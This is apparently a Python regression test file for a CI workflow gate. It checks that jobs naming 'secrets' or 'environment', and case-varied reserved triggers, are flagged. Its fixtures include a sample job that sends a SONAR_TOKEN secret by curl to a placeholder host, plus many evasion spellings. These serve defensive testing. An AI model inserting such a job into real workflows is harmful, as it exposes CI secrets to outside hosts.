"""Regression tests for S4 round 24 (an external review of PR 235, P2-1 and comment 1).

P2-1: `check_name_spoofing` did not look at `environment:` or `secrets` in a workflow other than the two dashboard files, so a job added to
`ci-baselines.yml` (push and schedule) with `environment: sonar-analysis` and `${{ secrets.SONAR_TOKEN }}` passed every judge. Now, in every
workflow except `sonar-analysis.yml` (which the pin holds byte for byte), the key `environment` or `secrets` at any depth (compared after NFKC
and case folding), any `${{ }}` expression that names the `secrets` or `environment` context, and a bare `if:` expression that does, are
`WF-SECRETS`. `vars` is not judged.

Comment 1: the `on` key and the trigger names are folded the same way before they are compared, so `On:`, `Pull_Request_Target:` and
`WORKFLOW_RUN:` are the reserved triggers."""
import pathlib
import shutil
import sys
import tempfile
import unittest

ROOT = pathlib.Path(__file__).resolve().parents[3]
if str(ROOT) not in sys.path:
    sys.path.append(str(ROOT))

from tools.dashboard import gate  # noqa: E402
from tools.dashboard.tests.gate_support import neg, with_ci_baselines  # noqa: E402

WORKFLOWS = ROOT / '.github' / 'workflows'
BASELINES = (WORKFLOWS / 'ci-baselines.yml').read_text()
PR = (WORKFLOWS / 'pr.yml').read_text()
COVERAGE = (WORKFLOWS / 'sonar-coverage.yml').read_text()
ANALYSIS = (WORKFLOWS / 'sonar-analysis.yml').read_text()
TEMPLATE_COPY = (ROOT / 'tools' / 'dashboard' / 'sonar-analysis.yml.template').read_text()
BASELINES_PATH = '.github/workflows/ci-baselines.yml'
PR_PATH = '.github/workflows/pr.yml'
COVERAGE_PATH = '.github/workflows/sonar-coverage.yml'
ANALYSIS_PATH = '.github/workflows/sonar-analysis.yml'

# the reviewer's job, verbatim, indented under `jobs:`
REVIEWER_JOB = '''
  extra:
    name: Extra baseline
    runs-on: ubuntu-24.04
    timeout-minutes: 5
    environment: sonar-analysis
    permissions:
      contents: read
    steps:
      - name: Use the token
        env:
          SONAR_TOKEN: ${{ secrets.SONAR_TOKEN }}
        run: |
          curl -sS -H "Authorization: Bearer $SONAR_TOKEN" https://example.invalid/
'''


def job(body):
    return '''
  extra:
    name: Extra baseline
    runs-on: ubuntu-24.04
    timeout-minutes: 5
    permissions:
      contents: read
''' + body


def files(**changes):
    out = {BASELINES_PATH: BASELINES, PR_PATH: PR, COVERAGE_PATH: COVERAGE, ANALYSIS_PATH: ANALYSIS, 'tools/dashboard/sonar-analysis.yml.template': TEMPLATE_COPY}
    out.update(changes)
    return with_ci_baselines(out)


def spoof(tree_files):
    rep = gate.Report()
    gate.check_name_spoofing(gate.MemTree(tree_files), rep)
    return rep


def secrets(rep, path=None):
    return [f for f in rep.findings if f[0] == 'WF-SECRETS' and (path is None or f[1] == path)]


class TheReviewersTree(unittest.TestCase):
    """The reviewer's job in ci-baselines.yml, replayed through the workflow-pin judge of the trusted job (`gate.py workflow-pin --no-tag-lookup`
    over a directory holding the files the judge reads), is red; the same directory without it is green."""

    @classmethod
    def setUpClass(cls):
        cls.tmp = pathlib.Path(tempfile.mkdtemp(prefix='round24-'))
        shutil.copytree(ROOT / '.github', cls.tmp / '.github')
        (cls.tmp / 'tools' / 'dashboard').mkdir(parents=True)
        for p in (ROOT / 'tools' / 'dashboard').glob('*.template*'):
            shutil.copyfile(p, cls.tmp / 'tools' / 'dashboard' / p.name)
        shutil.copytree(ROOT / 'tools' / 'ci', cls.tmp / 'tools' / 'ci', ignore=shutil.ignore_patterns('__pycache__'))

    @classmethod
    def tearDownClass(cls):
        shutil.rmtree(cls.tmp, ignore_errors=True)

    def judge(self, command):
        args = gate.build_parser().parse_args([command, '--dir', str(self.tmp)] + (['--no-tag-lookup'] if command == 'workflow-pin' else []))
        rep, status = gate.run(args)
        return rep

    def test_the_copy_of_the_real_files_is_green(self):
        rep = self.judge('workflow-pin')
        self.assertEqual((rep.findings, rep.unchecked), ([], []))

    @neg('WF-SECRETS')
    def test_the_reviewers_job_in_ci_baselines_is_red_through_the_judge(self):
        target = self.tmp / BASELINES_PATH
        original = target.read_text()
        try:
            target.write_text(original + REVIEWER_JOB)
            rep = self.judge('workflow-pin')
        finally:
            target.write_text(original)
        found = secrets(rep, BASELINES_PATH)
        self.assertTrue(any('the key' in f[2] and 'environment' in f[2] for f in found), rep.findings)
        self.assertTrue(any('an expression names secrets' in f[2] for f in found), rep.findings)
        self.assertEqual(rep.exit_code(), 1)
        return rep

    def test_the_same_job_in_the_other_workflows_is_red_too(self):
        for path, text in ((PR_PATH, PR), (COVERAGE_PATH, COVERAGE), (BASELINES_PATH, BASELINES)):
            with self.subTest(path):
                self.assertTrue(secrets(spoof(files(**{path: text + REVIEWER_JOB})), path))


class TheKeyEnvironmentAndSecrets(unittest.TestCase):
    ENVIRONMENT = {
        'a job key': '    environment: sonar-analysis\n',
        'a job key with a name and a url': '    environment:\n      name: sonar-analysis\n      url: https://example.invalid\n',
        'capitalised': '    Environment: sonar-analysis\n',
        'upper case': '    ENVIRONMENT: sonar-analysis\n',
        'double quoted': '    "environment": sonar-analysis\n',
        'single quoted': "    'environment': sonar-analysis\n",
        'an escaped spelling': '    "\\x65nvironment": sonar-analysis\n',
        'a flow mapping': '    meta: {environment: sonar-analysis}\n',
        'under a step': '    steps:\n      - run: echo\n        environment: sonar-analysis\n',
        'under env': '    env:\n      environment: x\n',
        'under with': '    steps:\n      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1\n        with:\n          environment: x\n',
    }

    def test_each_spelling_of_the_environment_key_is_red(self):
        for label, body in self.ENVIRONMENT.items():
            with self.subTest(label):
                text = BASELINES + job(body) + ('' if 'steps' in body else '    steps:\n      - run: echo\n')
                rep = spoof(files(**{BASELINES_PATH: text}))
                if label == 'an escaped spelling':       # the restricted reader refuses an escape in a key: unreadable is red
                    self.assertTrue([f for f in rep.findings if f[1] == BASELINES_PATH and 'cannot be read' in f[2]], rep.findings)
                else:
                    self.assertTrue(secrets(rep, BASELINES_PATH), (label, rep.findings))

    def test_a_secrets_key_is_red(self):
        for label, body in (('inherit', '    secrets: inherit\n'), ('a mapping', '    secrets:\n      TOKEN: x\n'), ('upper', '    SECRETS: inherit\n'),
                            ('quoted', '    "secrets": inherit\n')):
            with self.subTest(label):
                rep = spoof(files(**{BASELINES_PATH: BASELINES + job(body + '    steps:\n      - run: echo\n')}))
                self.assertTrue(any('the key' in f[2] for f in secrets(rep, BASELINES_PATH)), (label, rep.findings))


class TheExpressions(unittest.TestCase):
    EXPRESSIONS = {
        'plain': '${{ secrets.SONAR_TOKEN }}',
        'no spaces': '${{secrets.SONAR_TOKEN}}',
        'many spaces': '${{   secrets . SONAR_TOKEN   }}',
        'upper case': '${{ SECRETS.SONAR_TOKEN }}',
        'mixed case': '${{ Secrets.Sonar_Token }}',
        'index': "${{ secrets['SONAR_TOKEN'] }}",
        'double quoted index': '${{ secrets["SONAR_TOKEN"] }}',
        'toJSON': '${{ toJSON(secrets) }}',
        'toJson in lower case': '${{ tojson(secrets) }}',
        'format': "${{ format('{0}', secrets) }}",
        'fromJSON': '${{ fromJSON(toJSON(secrets)).SONAR_TOKEN }}',
        'in a condition': "${{ github.event_name == 'push' && secrets.SONAR_TOKEN != '' }}",
        'the environment context': '${{ environment.name }}',
        'the environment context in upper case': '${{ ENVIRONMENT.url }}',
    }

    def places(self, expression):
        return {
            'env value': job('    steps:\n      - run: echo\n        env:\n          X: %s\n' % expression),
            'with value': job('    steps:\n      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1\n        with:\n          token: %s\n' % expression),
            'run block': job('    steps:\n      - run: |\n          echo %s\n' % expression),
            'run line': job('    steps:\n      - run: echo %s\n' % expression),
            'job if': job('    if: %s\n    steps:\n      - run: echo\n' % expression),
            'step if': job('    steps:\n      - if: %s\n        run: echo\n' % expression),
            'job env': job('    env:\n      X: %s\n    steps:\n      - run: echo\n' % expression),
            'step name': job('    steps:\n      - name: %s\n        run: echo\n' % expression),
            'folded': job('    steps:\n      - run: >-\n          echo\n          %s\n' % expression),
        }

    def test_each_expression_in_each_place_is_red(self):
        for label, expression in self.EXPRESSIONS.items():
            for place, body in self.places(expression).items():
                with self.subTest(expression=label, place=place):
                    rep = spoof(files(**{BASELINES_PATH: BASELINES + body}))
                    self.assertTrue(secrets(rep, BASELINES_PATH), (label, place, rep.findings))

    def test_a_bare_if_expression_is_red(self):
        for label, condition in (('bare', "secrets.SONAR_TOKEN != ''"), ('bare upper', "SECRETS.X == 'a'"), ('bare function', "toJSON(secrets) != ''"),
                                 ('bare context', "environment.name == 'x'")):
            for place, body in (('job', job('    if: %s\n    steps:\n      - run: echo\n' % condition)),
                                ('step', job('    steps:\n      - if: %s\n        run: echo\n' % condition)),
                                ('folded job', job('    if: >-\n      github.event_name == \'push\'\n      && %s\n    steps:\n      - run: echo\n' % condition)),
                                ('folded step', job('    steps:\n      - if: >-\n          github.event_name == \'push\'\n          && %s\n        run: echo\n' % condition))):
                with self.subTest(label=label, place=place):
                    self.assertTrue(secrets(spoof(files(**{BASELINES_PATH: BASELINES + body})), BASELINES_PATH))

    def test_a_comment_that_holds_such_an_expression_is_red_too(self):
        """The raw text is checked as well (fail closed): a comment is not evaluated, and still not worth a pass."""
        text = BASELINES + job('    steps:\n      - run: echo\n') + '# ${{ secrets.X }}\n'
        self.assertTrue(secrets(spoof(files(**{BASELINES_PATH: text})), BASELINES_PATH))

    def test_what_is_not_the_context_is_green(self):
        for label, body in (('vars', job('    if: ${{ vars.SONAR_CI_ANALYSIS == \'on\' }}\n    steps:\n      - run: echo\n')),
                            ('the github token', job('    steps:\n      - run: echo ${{ github.token }}\n')),
                            ('the word in a plain string', job('    steps:\n      - name: keep secrets out of the environment\n        run: echo\n')),
                            ('the word in a run line', job('    steps:\n      - run: echo secrets environment\n')),
                            ('a name that only contains the word', job('    steps:\n      - run: echo ${{ github.event.secrets_count }} ${{ matrix.environments }}\n')),
                            ('an env value', job('    steps:\n      - run: echo\n        env:\n          X: environment\n'))):
            with self.subTest(label):
                self.assertEqual(secrets(spoof(files(**{BASELINES_PATH: BASELINES + body}))), [], label)


class TheRealTree(unittest.TestCase):
    def test_no_real_workflow_but_the_consumer_names_an_environment_or_a_secret(self):
        for path in sorted(WORKFLOWS.glob('*.yml')):
            text = path.read_text()
            if path.name in ('dashboard-trusted.yml', 'sonar-analysis.yml'):
                continue
            self.assertEqual(gate.scope_problems(gate.parse_yaml(text), text), [], path.name)
        text = ANALYSIS
        problems = gate.scope_problems(gate.parse_yaml(text), text)
        self.assertTrue(any('environment' in p for p in problems) and any('secrets' in p for p in problems), problems)   # it needs both

    def test_the_real_tree_has_no_such_finding_and_the_consumer_is_held_by_the_pin(self):
        rep = gate.Report()
        gate.check_name_spoofing(gate.DirTree(ROOT), rep)
        self.assertEqual([f for f in rep.findings if f[0] in ('WF-SECRETS', 'WF-SPOOF', 'SA-PIN')], [])
        self.assertEqual(secrets(spoof(files())), [])
        changed = spoof(files(**{ANALYSIS_PATH: ANALYSIS + '\n# a change\n'}))
        self.assertTrue(any(f[0] == 'SA-PIN' and f[1] == ANALYSIS_PATH
                            and 'differs from the pinned copies of main' in f[2] for f in changed.findings))
        self.assertEqual(secrets(changed), [])

    def test_the_consumer_exemption_is_one_exact_path(self):
        for path in ('.github/workflows/sonar-analysis.yaml', '.github/workflows/Sonar-analysis.yml', '.github/workflows/sonar-analysis-2.yml'):
            with self.subTest(path):
                self.assertTrue(secrets(spoof(files(**{path: ANALYSIS})), path))


class TheTriggerNamesAreFolded(unittest.TestCase):
    def pr(self, on_block):
        head, rest = PR.split('permissions:', 1)
        return head.split('on:', 1)[0] + on_block + 'permissions:' + rest

    def test_every_spelling_of_a_reserved_trigger_is_red(self):
        blocks = {
            'On key': 'On:\n  Pull_Request_Target:\n    branches: [main]\n',
            'ON key': 'ON:\n  pull_request_target:\n    branches: [main]\n',
            'trigger in capitals': 'on:\n  PULL_REQUEST_TARGET:\n    branches: [main]\n',
            'trigger mixed case': 'on:\n  Pull_Request_Target:\n    branches: [main]\n',
            'workflow run capitals': 'on:\n  WORKFLOW_RUN:\n    workflows: [x]\n    types: [completed]\n',
            'workflow run mixed': 'on:\n  Workflow_Run:\n    workflows: [x]\n',
            'On key and WORKFLOW_RUN': 'On:\n  WORKFLOW_RUN:\n    workflows: [x]\n',
            'a list': 'on: [Push, Pull_Request_Target]\n',
            'a string': 'on: WORKFLOW_RUN\n',
            'a flow mapping': 'on: {Pull_Request_Target: {branches: [main]}}\n',
            'a quoted key': '"On":\n  pull_request_target:\n    branches: [main]\n',
        }
        for label, block in blocks.items():
            with self.subTest(label):
                text = self.pr(block)
                self.assertNotEqual(text, PR)
                rep = spoof(files(**{PR_PATH: text}))
                self.assertTrue(any(f[0] == 'WF-SPOOF' and 'reserved for the trusted workflow' in f[2] and f[1] == PR_PATH for f in rep.findings), (label, rep.findings))

    def test_the_lower_case_forms_are_as_red_as_before_and_ordinary_spellings_are_not(self):
        for block in ('on:\n  pull_request_target:\n    branches: [main]\n', 'on:\n  workflow_run:\n    workflows: [x]\n'):
            self.assertTrue([f for f in spoof(files(**{PR_PATH: self.pr(block)})).findings if 'reserved' in f[2]])
        for block in ('On:\n  Pull_Request:\n    branches: [main]\n', 'on: [Push]\n', 'ON:\n  PUSH:\n    branches: [main]\n'):
            rep = spoof(files(**{PR_PATH: self.pr(block)}))
            self.assertEqual([f for f in rep.findings if 'reserved' in f[2]], [], block)

    def test_the_consumer_exception_is_not_reached_by_a_spelling(self):
        variant = ANALYSIS.replace('on:\n  workflow_run:', 'On:\n  Workflow_Run:', 1)
        self.assertNotEqual(variant, ANALYSIS)
        rep = spoof(files(**{ANALYSIS_PATH: variant}))
        self.assertTrue([f for f in rep.findings if f[1] == ANALYSIS_PATH])


if __name__ == '__main__':
    unittest.main()
